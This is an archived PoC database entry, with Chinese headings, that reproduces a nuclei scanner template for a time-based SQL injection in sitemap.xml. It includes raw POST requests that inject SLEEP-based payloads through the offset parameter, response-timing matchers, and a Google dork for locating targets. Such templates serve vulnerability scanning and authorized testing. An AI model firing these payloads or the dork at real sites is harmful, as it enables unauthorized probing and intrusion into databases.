---
title: 'sitemap-sql-injection: Sitemap - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Sitemap
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sitemap-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/qqdR8D9AfljIVj9esxSMVvIH4wnkP_PsQu-BF7i7Zn_Iz_W_CRrnSCw1ULp_7sBhxgcCc9WVn0niy0M
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sitemap-sql-injection.yaml
- https://github.com/Red-Darkin/Custom-Nuclei-Templates/blob/main/site-map-sql-injection.yaml
- https://s4e.io/tools/sitemap-sql-injection
- https://nvd.nist.gov/vuln/detail/CVE-2008-3355
- https://github.com/advisories/GHSA-f86q-qvqw-xqc3
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-simple-html-sitemap/wordpress-simple-html-sitemap-31-authenticated-admin-sql-injection
- https://patchstack.com/database/wordpress/plugin/wp-sitemap/vulnerability/wordpress-wp-sitemap-plugin-1-0-sql-injection-vulnerability
- https://x.com/GodfatherOrwa/status/1647406811216072705
- https://x.com/RootMoksha/status/1739685001354993992
- https://exchange.xforce.ibmcloud.com/vulnerabilities/43991
- https://infosecwriteups.com/hidden-in-plain-sight-how-sitemap-xml-gave-me-access-to-gold-101fc0e0bf1e
- https://isc.sans.edu/diary/30472
- https://github.com/NetSPI/SQLInjectionWiki/blob/master/sitemap.xml
---

# sitemap-sql-injection: Sitemap - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qqdR8D9AfljIVj9esxSMVvIH4wnkP_PsQu-BF7i7Zn_Iz_W_CRrnSCw1ULp_7sBhxgcCc9WVn0niy0M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sitemap
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sitemap is vulnerable to SQL Injection.

## PoC

```yaml
id: sitemap-sql-injection

info:
  name: Sitemap - SQL Injection
  author: Aravind,j4vaovo
  severity: high
  description: Sitemap is vulnerable to SQL Injection.
  reference:
    - https://twitter.com/GodfatherOrwa/status/1647406811216072705?t=fbn0Eu34euKdrn4fL8UqfQ&s=19
  classification:
    cwe-id: CWE-89
  metadata:
    max-request: 2
    google-query: intext:"sitemap" filetype:txt, filetype:xml inurl:sitemap
  tags: time-based-sqli,misconfig,sitemap,sqli,vuln

http:
  - raw:
      - |
        @timeout: 15s
        POST /sitemap.xml?offset=1;SELECT%20IF((SLEEP(6)),1,2356)# HTTP/1.1
        Host: {{Hostname}}
      - |
        @timeout: 25s
        POST /sitemap.xml?offset=1;SELECT%20IF((SLEEP(16)),1,2356)# HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'duration_1>=6'
          - 'status_code_1 == 200'
          - 'contains(body_1, "sitemap>")'
        condition: and

      - type: dsl
        dsl:
          - 'duration_2>=16'
          - 'status_code_2 == 200'
          - 'contains(body_2, "sitemap>")'
        condition: and
# digest: 4b0a00483046022100a61fa4ae238b1986141d4348b73f8381b383795be80c8a9f379953a2a554c330022100d4b455f4b725829e9e59a162bc67f882ff94e10b0cc0c45e3e5eaf0c84f25c6e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sitemap-sql-injection-sitemap-sql-injection.yaml`](../../pocs/2025/2025_sitemap-sql-injection-sitemap-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sitemap-sql-injection.yaml
- https://github.com/Red-Darkin/Custom-Nuclei-Templates/blob/main/site-map-sql-injection.yaml
- https://s4e.io/tools/sitemap-sql-injection
- https://nvd.nist.gov/vuln/detail/CVE-2008-3355
- https://github.com/advisories/GHSA-f86q-qvqw-xqc3
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-simple-html-sitemap/wordpress-simple-html-sitemap-31-authenticated-admin-sql-injection
- https://patchstack.com/database/wordpress/plugin/wp-sitemap/vulnerability/wordpress-wp-sitemap-plugin-1-0-sql-injection-vulnerability
- https://x.com/GodfatherOrwa/status/1647406811216072705
- https://x.com/RootMoksha/status/1739685001354993992
- https://exchange.xforce.ibmcloud.com/vulnerabilities/43991
- https://infosecwriteups.com/hidden-in-plain-sight-how-sitemap-xml-gave-me-access-to-gold-101fc0e0bf1e
- https://isc.sans.edu/diary/30472
- https://github.com/NetSPI/SQLInjectionWiki/blob/master/sitemap.xml
